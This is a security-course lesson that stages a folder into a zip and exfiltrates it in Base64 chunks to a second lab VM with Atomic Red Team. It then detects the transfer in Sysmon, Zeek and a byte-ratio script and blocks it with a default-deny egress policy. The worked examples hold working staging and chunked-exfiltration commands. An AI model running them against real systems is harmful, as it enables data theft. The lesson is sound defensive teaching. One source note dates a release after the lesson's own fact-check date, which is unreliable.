# Lesson C.5: Data staging and exfiltration

Elective C: Attack and defense pairs · about 80 minutes · status: reviewed · facts checked 2026-11-27

## Why this matters

Most intrusions that end in a breach notice end the same way: the attacker gathers what they want in one place, packs it, and sends it somewhere they control. MITRE ATT&CK splits that into two techniques. Data Staged, T1074, is collecting data in a central location or directory before exfiltration, often in a temporary folder and often compressed or encrypted. Exfiltration Over Alternative Protocol, T1048, is sending it over a protocol other than the existing command and control channel, and Data Transfer Size Limits, T1030, is sending it in fixed-size chunks instead of whole files, to stay under data-transfer thresholds.

This lesson runs that ending as a pair, the way the lessons from [Persistence with scheduled tasks](C-01_persistence-with-scheduled-tasks.md) (Lesson C.1) to [Kerberoasting end to end](C-04_kerberoasting-end-to-end.md) (Lesson C.4) did for their techniques. An ordinary user stages a folder into a zip in their temp folder and posts it, chunk by chunk, to a receiver on another lab machine. You find what the endpoint and the network recorded, check whether the lab's Sysmon configuration saw the staging at all, write two detections, apply a default-deny outbound firewall policy, and show the same transfer failing. Then you look at what the control broke that you didn't intend to break.

Scope is the same as the earlier pairs. The data is a folder of Windows' own PowerShell module files, the receiver is a lab VM on a host-only network, and nothing leaves your PC.

## Before you start

This lesson builds on these:

- The stages from foothold to impact, including collection and exfiltration, from [From foothold to impact](../12_Threats_attacks_and_threat_modeling/12-06_attack-progression.md) (Lesson 12.6).
- Stateful firewalls, egress rules and Windows Defender Firewall, from [Firewalls](../06_Network_defenses/06-01_firewalls.md) (Lesson 6.1).
- Sysmon, its include and exclude rules and the process-creation event, from [Windows logging and Sysmon](../07_Windows/07-05_windows-logging.md) (Lesson 7.5).
- Reading Zeek's `conn.log` and following one connection across sources, from [Network forensics](../17_Digital_forensics/17-06_network-forensics.md) (Lesson 17.6).
- Atomic Red Team and the rules for running tests safely in a snapshotted, isolated VM, from [Testing detections with adversary emulation](../15_Detection_engineering/15-05_adversary-emulation.md) (Lesson 15.5).

To run the lab yourself you need the Windows 11 lab VM with an ordinary account and an administrator account, Sysmon installed with the configuration from [What to log and why](../14_Logging_SIEM_and_security_operations/14-01_log-sources.md) (Lesson 14.1), Invoke-AtomicRedTeam installed as [Testing detections with adversary emulation](../15_Detection_engineering/15-05_adversary-emulation.md) (Lesson 15.5) shows, and a second VM on the same host-only network to receive the data (the run used Kali Linux; any Linux VM with Python 3 works). Take powered-off snapshots of both first. For the network view you need Zeek, which [Intrusion detection and prevention](../06_Network_defenses/06-06_ids-ips.md) (Lesson 6.6) installed in WSL. If you have no VMs, Try it Parts 1 and 2 use the run's records as supplied data in WSL.

If you switched the Windows hypervisor off to speed up VirtualBox, switch it back on and restart before Try it Parts 1 and 2, which run in WSL. The note in [Lateral movement with remote services](C-07_lateral-movement-with-remote-services.md) (Lesson C.7) (Before you start) has the command and what it costs.

## What you'll be able to do

- Stage a folder into an archive and send it out in chunks with two Atomic Red Team tests, and prove what arrived by rebuilding the file on the receiver.
- Check a Sysmon configuration for the events a staging detection needs, and fall back to the process-creation event when the file event isn't collected.
- Find the transfer in Sysmon network events and in Zeek's `http.log` and `conn.log`, and write a detection on outbound volume per destination.
- Apply a default-deny outbound firewall policy, show the transfer failing in the firewall's drop log, and name what else the policy blocked.

## Staging data and sending it out as an attacker and the trail it leaves

### The problem

Northstar's finance team keeps reports on a file share that every employee's laptop can reach. The security lead asks two questions: if an attacker had an ordinary employee's account on one laptop, could they get a folder of those files off the network, and what would the SOC have to show for it afterward?

### Staging, then sending in pieces

An attacker rarely sends files one at a time as they find them. **Data staging** is gathering the files into one place first, usually one archive in a temporary folder: one object to move, smaller once compressed, and a single name to delete afterward. ATT&CK's T1074.001, Local Data Staging, is the version on the victim's own machine.

The sending is a choice of channel. T1048 covers protocols other than the command channel: HTTP, FTP, DNS, mail. Many defenses watch for one large upload, so T1030 describes the countermeasure: **chunked exfiltration**, cutting the file into fixed-size pieces and sending each in its own request, so that no single transfer looks large. The two tests this lesson uses do exactly that. Atomic Red Team's T1074.001 test 3, "Zip a Folder with PowerShell for Staging in Temp", runs `Compress-Archive` on a folder and writes the zip to `$env:TEMP`. T1030 test 2, "Network-Based Data Transfer in Small Chunks", reads a file in blocks of a chosen size, converts each block to Base64 text and posts it with `Invoke-WebRequest`. Neither needs administrator rights.

### Worked example: staging and sending

The run was on November 26, 2026, in the course's Windows 11 lab VM, joined to the lab domain and signed in as `NSLAB\jlee` (medium integrity, no administrator groups), with its NAT adapter disconnected after the Atomic Red Team install. The receiver was a Kali Linux VM on the host-only network at `192.168.56.20`, running a 10-line Python script that saves the body of every POST to a numbered `.part` file in one folder, `~/exfil` here, and answers `ok`. VirtualBox recorded every packet on the Windows VM's host-only adapter to a file, standing in for a network tap.

The first attempt used test 3's default folder, `atomics\T1074.001\bin\Folder_to_zip`. It holds one empty file, and the zip came out at 144 bytes, too small to show anything. The second pointed the test at the T1003.001 atomics folder and printed `Exception calling ".ctor" with "1" argument(s): "Stream was not readable."` from inside `Compress-Archive`, then `Exit code: 0`, and no zip existed. A test's exit code tells you that the test's wrapper finished, not that the technique worked; always check for the artifact. The third pointed it at a folder of Windows' own module files:

**Windows PowerShell**

```powershell
# Run test 3 for T1074.001: zip the PowerShell Archive module folder into $env:TEMP\stage.zip
Invoke-AtomicTest T1074.001 -TestNumbers 3 -InputArgs @{input_file='C:\Windows\System32\WindowsPowerShell\v1.0\Modules\Microsoft.PowerShell.Archive'; output_file='$env:TEMP\stage.zip'}
# Show the staged file and its SHA-256 hash
Get-Item $env:TEMP\stage.zip | Format-List FullName,Length,LastWriteTime; (Get-FileHash $env:TEMP\stage.zip).Hash
```

```text
Executing test: T1074.001-3 Zip a Folder with PowerShell for Staging in Temp
Exit code: 0
Done executing test: T1074.001-3 Zip a Folder with PowerShell for Staging in Temp

FullName      : C:\Users\jlee\AppData\Local\Temp\stage.zip
Length        : 15703
LastWriteTime : 11/26/2026 6:04:55 PM

7629A2F8DD410D4BFD232316AAD3591320263C74C3AE68302EA02B631245EBCF
```

Three files, 125,399 bytes, became one 15,703-byte zip. Then the send, 1 KB at a time. `source_file_path` is pasted into the test's command as written, so the path needs its own quotes inside the value:

**Windows PowerShell**

```powershell
# Run test 2 for T1030: post stage.zip to the receiver in 1 KB chunks, each Base64-encoded
Invoke-AtomicTest T1030 -TestNumbers 2 -InputArgs @{source_file_path="'$env:TEMP\stage.zip'"; destination_url='http://192.168.56.20:8080/upload'; chunk_size=1}
```

Each request printed a response object with `StatusCode : 200` and `Content` `ok`, then `Exit code: 0`. On the receiver, count the saved chunks and rebuild the file:

**Linux**

```bash
# On the receiver: count the saved chunks, total their size, decode each in order and hash the result
cd ~/exfil && ls | wc -l && du -cb *.part | tail -1 && for f in $(ls *.part | sort); do base64 -d "$f"; done > rebuilt.zip && ls -l rebuilt.zip && sha256sum rebuilt.zip
```

```text
16
20980   total
-rw-rw-r-- 1 kali kali 15703 Nov 26 21:11 rebuilt.zip
7629a2f8dd410d4bfd232316aad3591320263c74c3ae68302ea02b631245ebcf  rebuilt.zip
```

Sixteen posts, fifteen of 1,368 bytes and one of 460, all within one second, from `192.168.56.109`. Base64 turns every 3 bytes into 4 characters, so a 1,024-byte block became 1,368 characters and the whole file grew from 15,703 to 20,980 bytes on the wire. Decoded and joined in order, the pieces have the same SHA-256 as the staged zip: the attacker has the whole file. (The receiver's clock ran two hours ahead of the Windows VM's; only the order matters here.)

### Worked example: the trail on the endpoint and the wire

The first attempt at this check ran as `jlee` and returned nothing at all, not even a count; `-ErrorAction SilentlyContinue` had hidden whatever stopped it. When the command was run again without that option in a later session, it failed for Jordan Lee (`jlee`) with `Attempted to perform an unauthorized operation.`: an ordinary user may not read the Sysmon log. The same command as an administrator, over the 15 minutes around the run:

**Windows PowerShell**

```powershell
# Count Sysmon events from the last 15 minutes by event ID
$ev = Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational'; StartTime=(Get-Date).AddMinutes(-15)}; $ev | Group-Object Id | Sort-Object {[int]$_.Name} | Format-Table Count,Name -AutoSize
# Count file-creation events (ID 11) that name a zip
'Event 11 naming a zip: ' + ($ev | Where-Object { $_.Id -eq 11 -and $_.Message -match '\.zip' } | Measure-Object).Count
```

```text
Count Name
----- ----
   87 1
   16 3
    2 5
  372 11
   10 12
   36 13
  119 22

Event 11 naming a zip: 0
```

Hundreds of file-creation events, and not one for any of the three zips. The lab's configuration is the published one from [What to log and why](../14_Logging_SIEM_and_security_operations/14-01_log-sources.md) (Lesson 14.1), and its `FileCreate` section is an include list: start-menu and startup folders, downloads, and a list of extensions such as `.ps1`, `.bat`, `.dll` and `.exe`. `.zip` isn't on it, so Sysmon never wrote the event a staging detection would want first. The process that made the zip was still recorded, because process creation is collected:

**Windows PowerShell**

```powershell
# Show process creations in the last 20 minutes whose command line runs Compress-Archive
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational'; Id=1; StartTime=(Get-Date).AddMinutes(-20)} | ForEach-Object { $d=@{}; ([xml]$_.ToXml()).Event.EventData.Data | ForEach-Object { $d[$_.Name]=$_.'#text' }; [pscustomobject]@{Time=$_.TimeCreated.ToString('HH:mm:ss'); User=$d.User; Integrity=$d.IntegrityLevel; Image=Split-Path $d.Image -Leaf; Cmd=$d.CommandLine} } | Where-Object Cmd -match 'Compress-Archive' | Select-Object -First 1 | Format-List
```

```text
Time      : 18:04:54
User      : NSLAB\jlee
Integrity : Medium
Image     : powershell.exe
Cmd       : "powershell.exe" & {Compress-Archive -Path \""C:\Windows\System32\WindowsPowerShell\v1.0\Modules\Microsoft.PowerShell.Archive\"" -DestinationPath $env:TEMP\stage.zip -Force}
```

The two earlier attempts appeared the same way, at 18:03:28 and 18:02:03. The 16 network events (ID 3) were all one row once grouped: `powershell.exe`, `NSLAB\jlee`, `192.168.56.20`, port `8080`. The published configuration's `NetworkConnect` include list names `powershell.exe`, which is why they were collected at all.

On the wire, Zeek 8.0 read the VirtualBox capture in WSL (`/opt/zeek/bin/zeek -C -r c5-exfil.pcap LogAscii::use_json=T`). Its `http.log` held 16 lines; the first, trimmed to the fields that matter:

```text
{"id.orig_h":"192.168.56.109","id.resp_h":"192.168.56.20","id.resp_p":8080,"method":"POST","uri":"/upload","user_agent":"Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.26100.9711","request_body_len":1368,"status_code":200}
```

The request bodies add up to 20,980 bytes, matching the receiver. In `conn.log` the 16 connections to port 8080 carried 25,187 bytes out and 1,520 back, every one with `conn_state` `SF` (a normal open and close) and `service` `http`. Two more details are worth noticing. The user agent names `WindowsPowerShell`, the default for `Invoke-WebRequest`, which no browser sends. And Zeek's `files.log` gave each chunk the MIME type `text/plain`: Base64 hides that the content is a zip. The capture's timestamps (`ts` near 977) count seconds from when the VM started, not wall-clock time, so the network and endpoint views were matched on addresses, port and order, not on clock.

That answers the security lead: yes, an ordinary account could get the folder out, and the SOC would have the process, the destination and the volume, if it collects the right events and looks.

### Check your understanding

1. The staging test printed `Exit code: 0` on the attempt that made no zip. What should you check instead, and why?
2. Why did Sysmon record no file-creation event for `stage.zip`, and which event recorded the staging instead?
3. The zip was 15,703 bytes; the receiver got 20,980. Where did the extra 5,277 bytes come from?

## Detecting exfiltration and blocking it with egress rules

### The problem

The SOC wants a rule that would have caught this transfer, and the network team wants the transfer to fail in the first place. ATT&CK's mitigations for T1048 point both ways: network segmentation, allowing only necessary ports and traffic to leave; filtering network traffic, forcing traffic through proxies and dedicated servers; and data loss prevention. The lab has no proxy and no DLP product, but every Windows machine has a host firewall that can filter outbound traffic.

### A detection on outbound volume

Chunking defeats a rule that looks for one large upload. It doesn't change the total, and it doesn't change the shape: many connections to one destination, carrying far more out than back. So the rule adds up every connection per source, destination and port across the window, and flags any destination that received at least 10,000 bytes and at least five times what it sent back. On the run's `conn.log`, as an ordinary user in WSL:

**Linux**

```bash
# Write outbound.py: total bytes per source, destination and port from a Zeek conn.log in JSON
cat > outbound.py <<'EOF2'
import json, sys
from collections import defaultdict
# Sum bytes per source, destination and port from a Zeek conn.log written as JSON lines
MIN_OUT, MIN_RATIO = 10000, 5
flows = defaultdict(lambda: [0, 0, 0])
for line in open(sys.argv[1]):
    c = json.loads(line)
    f = flows[(c['id.orig_h'], c['id.resp_h'], c['id.resp_p'])]
    f[0] += 1; f[1] += c.get('orig_bytes') or 0; f[2] += c.get('resp_bytes') or 0
for (src, dst, port), (n, out, back) in sorted(flows.items(), key=lambda kv: -kv[1][1]):
    if out >= MIN_OUT and out >= MIN_RATIO * max(back, 1):
        print(f'{src} -> {dst}:{port}  conns={n} out={out} back={back} ratio={out / max(back, 1):.1f}')
EOF2
# Run it on the run's conn.log
python3 outbound.py conn.log
```

```text
192.168.56.109 -> 192.168.56.20:8080  conns=16 out=25187 back=1520 ratio=16.6
```

One line out of 133 connections: everything else in the capture was the VM's own background traffic, multicast name lookups and DHCP, none of it over 3,000 bytes. `max(back, 1)` avoids dividing by zero for one-way flows. The thresholds are lab numbers: 25 KB is nothing on a real network, where backups, software updates and video calls move gigabytes, so a real rule needs a baseline per host ([Baselines, anomalies and measurement](../15_Detection_engineering/15-02_baselines.md) (Lesson 15.2)) and usually an allowlist of known upload destinations. The endpoint gives a second signal that doesn't depend on volume: an `Invoke-WebRequest` user agent and Sysmon network events from `powershell.exe` to an address that isn't one of yours.

### The control: default-deny outbound

Windows Defender Firewall allows all outbound traffic by default. Microsoft's reference for `Set-NetFirewallProfile` describes the setting that changes that: `-DefaultOutboundAction Block` blocks outbound traffic that doesn't match an outbound rule. A **default-deny outbound** policy then needs an allow rule for each thing the machine legitimately reaches. In the lab, the only legitimate destination on the host-only network is the domain controller, so, as an administrator:

**Windows PowerShell**

```powershell
# Block outbound traffic by default on every profile and log what is dropped
Set-NetFirewallProfile -All -DefaultOutboundAction Block -LogBlocked True
# Allow outbound traffic to the domain controller only
New-NetFirewallRule -DisplayName 'Lab egress: domain controller only' -Direction Outbound -RemoteAddress 192.168.56.10 -Action Allow | Format-List DisplayName,Direction,Action,Enabled
# Show the result
Get-NetFirewallProfile | Format-Table Name,Enabled,DefaultOutboundAction,LogBlocked,LogFileName -AutoSize
```

```text
DisplayName : Lab egress: domain controller only
Direction   : Outbound
Action      : Allow
Enabled     : True

Name    Enabled DefaultOutboundAction LogBlocked LogFileName
----    ------- --------------------- ---------- -----------
Domain     True                 Block       True %systemroot%\system32\LogFiles\Firewall\pfirewall.log
Private    True                 Block       True %systemroot%\system32\LogFiles\Firewall\pfirewall.log
Public     True                 Block       True %systemroot%\system32\LogFiles\Firewall\pfirewall.log
```

Before the change, all three profiles showed `DefaultOutboundAction` `NotConfigured`, and outbound traffic was allowed: the first transfer got out, and Microsoft's page says the default setting when managing a computer is Allow. On a real network this policy comes from Group Policy with a carefully built allow list; in the lab the snapshot puts it back.

### Worked example: the transfer again, and what else it blocked

Jordan runs the same T1030 test against the same staged zip:

**Windows PowerShell**

```powershell
# Run test 2 for T1030 again with the egress policy in place, then check the staged file is still there
Invoke-AtomicTest T1030 -TestNumbers 2 -InputArgs @{source_file_path="'$env:TEMP\stage.zip'"; destination_url='http://192.168.56.20:8080/upload'; chunk_size=1}; Test-Path $env:TEMP\stage.zip
```

```text
Invoke-WebRequest : Unable to connect to the remote server
At line:7 char:2
+  Invoke-WebRequest -Uri http://192.168.56.20:8080/upload -Method Post ...
...
Exit code: 0
Done executing test: T1030-2 Network-Based Data Transfer in Small Chunks
True
```

Every chunk failed the same way, the test still reported `Exit code: 0`, and the receiver printed nothing. The staged zip is still on disk: the control stops the sending, not the staging, which is why the staging detection still matters. The capture shows no connections to port 8080 at all for this second attempt: the firewall refused each one before a packet left, so the network view has nothing to see. The evidence is on the endpoint, in the **firewall drop log** that `-LogBlocked True` turned on. Its header line names the fields. As an administrator, search it:

**Windows PowerShell**

```powershell
# Count dropped TCP connections from this VM to the receiver's port 8080 in the firewall log, then show the first two
$f = 'C:\Windows\System32\LogFiles\Firewall\pfirewall.log'; $m = Get-Content $f | Select-String 'DROP TCP 192\.168\.56\.109 192\.168\.56\.20 \d+ 8080'; 'drops to 192.168.56.20:8080: ' + $m.Count; $m | Select-Object -First 2 | ForEach-Object Line
```

```text
drops to 192.168.56.20:8080: 16
2026-11-26 18:13:45 DROP TCP 192.168.56.109 192.168.56.20 60690 8080 0 - 0 0 0 - - - SEND 8788
2026-11-26 18:13:46 DROP TCP 192.168.56.109 192.168.56.20 60691 8080 0 - 0 0 0 - - - SEND 8788
```

The log's header line reads `#Fields: date time action protocol src-ip dst-ip src-port dst-port size tcpflags tcpsyn tcpack tcpwin icmptype icmpcode info path pid`, so each line is a date and time, `DROP`, the protocol, both addresses and ports, `SEND` for outbound, and the process ID, here `8788`, the PowerShell process the test started. Sixteen drops, one per chunk. (A first version of this search put `8080` straight after the destination address and found none: the source port sits between them.)

The same log held one more drop, 30 seconds before the test:

```text
2026-11-26 18:13:15 DROP TCP 192.168.56.109 192.168.56.106 60685 1514 0 - 0 0 0 - - - SEND 3836
```

`192.168.56.106` port 1514 is the Wazuh server from [SIEM, EDR, NDR and XDR](../14_Logging_SIEM_and_security_operations/14-03_siem-and-edr.md) (Lesson 14.3), and port 1514 is the one its agents send events on. The egress policy cut the VM's log feed to the SIEM the moment it was applied, and nothing on the screen said so. A default-deny outbound policy that is missing an allow rule for your own monitoring blinds the SOC it was meant to help. Build the allow list from what the machine really sends (the firewall log in allow mode, or a few days of `conn.log`), and test that the SIEM still receives events after the change.

The picture sums up where each stage left a record, before and after the policy.

![Where each stage of the staging and exfiltration run was recorded, from the lab run of November 26, 2026. Four places, left to right: the Windows VM where jlee ran the tests, its host firewall, the wire between the machines as captured by VirtualBox and read with Zeek, and the receiver on a Kali VM. Staging: Sysmon Event ID 1 recorded powershell.exe running Compress-Archive, and there was no Event ID 11 for the zip because .zip is not on the configuration's FileCreate include list. First send, with outbound traffic allowed: Sysmon Event ID 3 recorded 16 connections from powershell.exe to 192.168.56.20 port 8080; the firewall logged nothing; Zeek's http.log held 16 POST requests and conn.log 25,187 bytes out against 1,520 back; the receiver saved 16 parts and rebuilt a file with the same SHA-256. Second send, after the default-deny outbound policy: every request failed with Unable to connect; the firewall's drop log held 16 DROP lines marked SEND with the test's process ID, and one more for the Wazuh agent's connection to port 1514; the wire showed nothing for port 8080; the receiver got nothing](assets/c-05-where-recorded.svg)

The cleanup ran the staging test's cleanup command and restored both VMs to their snapshots.

### Check your understanding

4. Chunking made every upload small. What does the `outbound.py` rule look at instead, and why does chunking not hide it?
5. After the egress policy, why did the network capture show nothing for the second attempt, and where was the evidence?
6. The egress policy blocked the exfiltration. Name two things it didn't stop or that it broke.

## Common mistakes

**Trusting a test's exit code.** Both atomics printed `Exit code: 0` on runs that did nothing: a zip that was never written and a transfer the firewall refused. Check the artifact: the file, the receiver, the log line.

**Assuming the event you need is collected.** A published Sysmon configuration is a set of choices. This one logs `.ps1` and `.exe` file creations but not `.zip`; read the section before writing a rule on it.

**Hunting for one big upload.** Chunking exists to beat that rule. Add up connections per destination over a window and compare bytes out with bytes back.

**Expecting a blocked transfer on the wire.** An egress block on the host stops the connection before a packet leaves. The record is the firewall's drop log, which is off until you turn it on.

**Applying default-deny without your own traffic on the allow list.** The lab's policy silently cut the Wazuh agent's feed. Build the allow list from what the machine actually sends, then confirm the SIEM still hears from it.

## Try it

This exercise takes about 40 minutes. Parts 1 and 2 run as your ordinary user in WSL with `jq` (from [Malware types](../12_Threats_attacks_and_threat_modeling/12-05_malware-types.md) (Lesson 12.5)) and `awk` in `~/mClab/exfil`, on records copied from this lesson's run plus a few made-up ones. Part 3 is optional and needs two lab VMs.

**Part 1: Uploads per destination, with the user agent**

Purpose: group HTTP uploads the way an analyst reads `http.log`, and see why volume alone is a weak signal.

Do: write four of the run's `http.log` lines, trimmed to the fields used here (marked `run`), and three made-up ones (marked `sample`) to a file, then group them:

**Linux**

```bash
# Make the folder and move into it
mkdir -p ~/mClab/exfil && cd ~/mClab/exfil
# Write seven HTTP requests: four from the lab run, three made-up samples
cat > http.jsonl <<'EOF2'
{"src":"run","orig":"192.168.56.109","host":"192.168.56.20:8080","method":"POST","uri":"/upload","ua":"WindowsPowerShell/5.1.26100.9711","req":1368,"status":200}
{"src":"run","orig":"192.168.56.109","host":"192.168.56.20:8080","method":"POST","uri":"/upload","ua":"WindowsPowerShell/5.1.26100.9711","req":1368,"status":200}
{"src":"run","orig":"192.168.56.109","host":"192.168.56.20:8080","method":"POST","uri":"/upload","ua":"WindowsPowerShell/5.1.26100.9711","req":1368,"status":200}
{"src":"run","orig":"192.168.56.109","host":"192.168.56.20:8080","method":"POST","uri":"/upload","ua":"WindowsPowerShell/5.1.26100.9711","req":460,"status":200}
{"src":"sample","orig":"192.168.56.120","host":"intranet.ad.lab.test","method":"GET","uri":"/reports/q3.pdf","ua":"Edg/142.0","req":0,"status":200}
{"src":"sample","orig":"192.168.56.120","host":"intranet.ad.lab.test","method":"POST","uri":"/timesheet","ua":"Edg/142.0","req":812,"status":200}
{"src":"sample","orig":"192.168.56.131","host":"files.example.net","method":"POST","uri":"/share/upload","ua":"Edg/142.0","req":48211,"status":201}
EOF2
# For each source and host: number of POSTs, total bytes sent and the user agents seen
jq -s -r 'map(select(.method == "POST")) | group_by([.orig, .host]) | .[] | {from: .[0].orig, to: .[0].host, posts: length, bytes: (map(.req) | add), agents: (map(.ua) | unique | join(","))} | "\(.from) -> \(.to) posts=\(.posts) bytes=\(.bytes) ua=\(.agents)"' http.jsonl
```

```text
192.168.56.109 -> 192.168.56.20:8080 posts=4 bytes=4564 ua=WindowsPowerShell/5.1.26100.9711
192.168.56.120 -> intranet.ad.lab.test posts=1 bytes=812 ua=Edg/142.0
192.168.56.131 -> files.example.net posts=1 bytes=48211 ua=Edg/142.0
```

`map(select(.method == "POST"))` keeps uploads only, `group_by` makes one group per source and host, and `add` sums the request bytes. Expected: the three lines above. Which line would a rule that only looks at bytes flag first, and what in the other columns makes the lab run's line the more suspicious one?

If it differs: an error about `null` usually means a line lost a field while pasting; `jq . http.jsonl` shows which.

**Part 2: Read the firewall's drop log**

Purpose: count refused connections per destination and process, and spot what the egress policy broke.

Do: write the firewall log below to a file and count the drops. The first four lines after the header are from the run; the last three are made up:

**Linux**

```bash
# Move into the lab folder
cd ~/mClab/exfil
# Write a firewall log: the header, four lines from the lab run, three made-up lines
cat > pfirewall.log <<'EOF2'
#Fields: date time action protocol src-ip dst-ip src-port dst-port size tcpflags tcpsyn tcpack tcpwin icmptype icmpcode info path pid
2026-11-26 18:13:15 DROP TCP 192.168.56.109 192.168.56.106 60685 1514 0 - 0 0 0 - - - SEND 3836
2026-11-26 18:13:45 DROP TCP 192.168.56.109 192.168.56.20 60690 8080 0 - 0 0 0 - - - SEND 8788
2026-11-26 18:13:46 DROP TCP 192.168.56.109 192.168.56.20 60691 8080 0 - 0 0 0 - - - SEND 8788
2026-11-26 18:13:46 DROP TCP 192.168.56.109 192.168.56.20 60705 8080 0 - 0 0 0 - - - SEND 8788
2026-11-26 18:20:02 DROP UDP 192.168.56.109 192.168.56.255 137 137 0 - - - - - - - SEND 4
2026-11-26 18:21:30 DROP TCP 192.168.56.109 192.168.56.106 60702 1514 0 - 0 0 0 - - - SEND 3836
2026-11-26 18:22:10 DROP TCP 192.168.56.109 203.0.113.50 60710 443 0 - 0 0 0 - - - SEND 5120
EOF2
# Count outbound drops by destination, port and process ID, most first
awk '$3 == "DROP" && $17 == "SEND" { n[$6 ":" $8 " pid " $18]++ } END { for (k in n) print n[k], k }' pfirewall.log | sort -rn
```

```text
3 192.168.56.20:8080 pid 8788
2 192.168.56.106:1514 pid 3836
1 203.0.113.50:443 pid 5120
1 192.168.56.255:137 pid 4
```

`awk` splits each line on spaces, so `$3` is the action, `$6` the destination address, `$8` the destination port, `$17` the direction and `$18` the process ID, matching the `#Fields` line. The header line fails the `$3 == "DROP"` test and is skipped. Expected: the four lines above. For each, say whether the drop is the policy working or the policy breaking something, and what you'd add to the allow list.

If it differs: if every count is 1, a field number is off by one; count the `#Fields` names again.

**Part 3: Run the pair yourself (optional, two lab VMs)**

Purpose: reproduce the staging, the transfer, both detections and the control on your own lab.

Do: take powered-off snapshots of the Windows VM and a Linux VM on the same host-only network, and start a packet capture of the Windows VM's host-only adapter (VirtualBox: `VBoxManage modifyvm <vm> --nictrace2 on --nictracefile2 <file>` while it is off). On the Linux VM, run a small receiver that saves each POST body to a numbered `.part` file in `~/exfil`. As an ordinary user on Windows, run T1074.001 test 3 on a folder of your choice and T1030 test 2 to the receiver; rebuild the file on the receiver and compare hashes. As an administrator, read Sysmon IDs 1, 3 and 11; then apply the default-deny policy with one allow rule, rerun the transfer, and read `pfirewall.log`. Run Zeek on the capture in WSL and `outbound.py` on its `conn.log`. Restore both snapshots.

Expected: the same shape: a matching hash, no Event 11 for the zip with the published configuration, one `outbound.py` line, a failed second transfer with one drop per chunk, and probably a drop you didn't expect.

If it differs: if the receiver gets nothing at all, check that the Windows VM can reach it (`Test-NetConnection <ip> -Port 8080`) and that the Linux VM's own firewall allows the port.

## Summary

- An ordinary user staged three files into one 15,703-byte zip in their temp folder and sent it out as 16 Base64 chunks to a lab receiver, which rebuilt it with the same SHA-256.
- The published Sysmon configuration recorded the staging process (Event 1, `Compress-Archive` in the command line) and every connection (Event 3), but no file event for the zip, because `.zip` isn't on its include list.
- Zeek's `http.log` and `conn.log` showed 16 POSTs to one address and port with a PowerShell user agent, 25,187 bytes out against 1,520 back.
- A rule that adds up bytes per destination over a window, and compares out with back, found the transfer among 133 connections despite the chunking.
- A default-deny outbound firewall policy with one allow rule made every chunk fail; the firewall's drop log recorded 16 drops from the test's process, and the wire showed nothing.
- The same policy dropped the Wazuh agent's connection to its server: an egress policy has to allow your own monitoring first.

### Key terms

- **Data staging:** Gathering collected files in one place, often one compressed archive in a temporary folder, before sending them out (ATT&CK T1074).
- **Chunked exfiltration:** Sending data out as many fixed-size pieces instead of one transfer, so that no single request looks large (ATT&CK T1030).
- **Default-deny outbound:** A firewall policy that blocks every outbound connection that doesn't match an allow rule; on Windows, `Set-NetFirewallProfile -DefaultOutboundAction Block`.
- **Firewall drop log:** The Windows Defender Firewall log (`pfirewall.log`) of connections refused by policy, written only when `LogBlocked` is on.

## Check your answers

1. **The artifact: the zip itself (`Get-Item`), and for a transfer, the receiver.** The exit code comes from the test's wrapper; `Compress-Archive` failed inside it and the wrapper still exited 0.
2. **The published configuration's `FileCreate` section is an include list without `.zip`, so Sysmon never wrote Event 11 for it.** Event 1, process creation, recorded `powershell.exe` running `Compress-Archive` with the destination path.
3. **Base64.** The test encodes each 1,024-byte block as text, and Base64 writes 4 characters for every 3 bytes, about a third more.
4. **The total bytes per source, destination and port across all connections, and the ratio of bytes out to bytes back.** Chunking makes each request small but sends the same total to the same place, and an upload sends far more than it receives.
5. **The firewall refused each connection on the host before any packet was sent, so there was nothing on the wire.** The evidence was in `pfirewall.log`: 16 `DROP TCP ... 8080 ... SEND 8788` lines.
6. **It didn't stop the staging (the zip was still on disk), and it would not stop data sent through an allowed destination, such as the domain controller's DNS.** It broke the Wazuh agent's connection to the SIEM on port 1514.

**Try it answers.**

1. Part 1: three lines. A bytes-only rule flags `files.example.net` first (48,211 bytes in one browser upload). The lab run's line is more suspicious on the other columns: several equal-sized posts to a bare IP address and port, and a `WindowsPowerShell` user agent, which no browser sends. These four rows are only part of the run; the full run was 16 posts and 20,980 bytes.
2. Part 2: four lines. `192.168.56.20:8080 pid 8788` is the policy working (the exfiltration). `192.168.56.106:1514 pid 3836` is the policy breaking the SIEM feed: add an allow rule for the Wazuh server on 1514 (and 1515 for enrollment). `203.0.113.50:443` and the broadcast to port 137 are made up: find out which program process 5120 is before deciding, and NetBIOS broadcasts are usually safe to leave blocked.
3. Part 3: the shape should match. Your sizes, ports and process IDs will differ.

## Sources and further reading

Sources and facts checked as of November 27, 2026. The lab run was on November 26, 2026 on the course's Windows 11 lab VM (joined to the lab domain, Sysmon v15.22 with the published configuration) and a Kali Linux VM as the receiver; every output above is copied from its screenshots or from Zeek 8.0.11 run on its capture.

- MITRE ATT&CK, [Data Staged, T1074](https://attack.mitre.org/techniques/T1074/), [Local Data Staging, T1074.001](https://attack.mitre.org/techniques/T1074/001/), [Exfiltration Over Alternative Protocol, T1048](https://attack.mitre.org/techniques/T1048/) and [Data Transfer Size Limits, T1030](https://attack.mitre.org/techniques/T1030/) (Enterprise ATT&CK v20.1 data, technique versions 1.5, 1.2, 1.6 and 1.2): descriptions and the T1048 mitigations (network segmentation, filtering network traffic, data loss prevention).
- Red Canary, [Atomic Red Team T1074.001](https://github.com/redcanaryco/atomic-red-team/blob/master/atomics/T1074.001/T1074.001.yaml) and [T1030](https://github.com/redcanaryco/atomic-red-team/blob/master/atomics/T1030/T1030.yaml) (checked November 26, 2026): T1074.001 test 3 and T1030 test 2, their commands and input arguments.
- Microsoft Learn, [Set-NetFirewallProfile](https://learn.microsoft.com/en-us/powershell/module/netsecurity/set-netfirewallprofile): `-DefaultOutboundAction` (Block blocks outbound traffic that doesn't match an outbound rule; the default when managing a computer is Allow), `-LogBlocked` and the default log path.
- Microsoft Learn, [Sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon) (v15.22 in the lab; v15.31 came out December 15, 2026): Event ID 3, network connection, and Event ID 11, FileCreate.
- SwiftOnSecurity, [sysmon-config](https://github.com/SwiftOnSecurity/sysmon-config) (`sysmonconfig-export.xml`, read November 26, 2026, 123,257 bytes): the `FileCreate` include list (no `.zip`) and `powershell.exe` in the `NetworkConnect` include list.
- Zeek Project, [Book of Zeek](https://docs.zeek.org/en/current/) (version 9.0.1 documentation; the lab ran Zeek 8.0.11): `conn.log` and `http.log` fields.

---

